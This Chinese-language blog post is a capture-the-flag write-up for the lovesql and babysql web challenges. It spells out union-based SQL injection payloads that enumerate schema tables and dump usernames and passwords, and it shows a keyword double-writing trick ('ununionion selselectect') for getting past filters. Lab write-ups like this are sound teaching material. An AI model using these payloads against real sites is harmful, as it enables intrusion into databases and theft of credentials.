---
title: "web-writeup"
date: 2025-11-04 20:00:00
categories:
  - CTF
tags:
  - Web
  - Reverse
  - CTF
---
# 【极客大挑战2019】——lovesql

（做完发现和less-1很像，都用了联合查询）<br>先用万能公式<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-1.png)<br>无果 找回显位置<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-2.png)<br>使用union联合查询，一直到第三位数才显示登录成功，说明列表数为3<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-3.png)<br>可以通过修改，确认2，3为回显位置<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-4.png)<br>使用1’union 1,2,database()<br>爆出当前数据库名——geek<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-5.png)<br>输入：<br>1’ union select 1,2,table_name from information_schema.tables where table_schema=database() limit 0,1#<br>爆出表一名：geekuser<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-6.png)<br>1’ union select 1,2,table_name from information_schema.tables where table_schema=database() limit 1,1#<br>爆出表二名：I0veysq1<br>知道表二名，与题目名lovesql相符，查找列名<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-7.png)<br>1’ union select 1,2,group_concat(column_name) from information_schema.columns where table_name=’l0ve1ysq1’ #<br>爆出列名：id,username,password<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-8.png)<br>1’ union select 1,2,group_concat(id,username,password) from l0ve1ysq1#<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-9.png)<br>爆出 flag<br>![极挑](https://sleepdayandnight.github.io/image/%E6%9E%81%E6%8C%91-10.png)

<!-- more -->

# 【极客大挑战2019】——babysql

主要解题方式同上<br>需要注意<br>![双写](https://sleepdayandnight.github.io/image/%E5%8F%8C%E5%86%99.png)<br>输入 1’union select 1,2,3#,说我的 1,2,3#使用错误，而没有显示union和select在其中的功效，说明这两者被过滤了<br>因此我们可以双写进行绕过:ununionion selselectect<br>通过不断的提示发现过滤的字符，随后双写<br>其他就一样了，不细说了
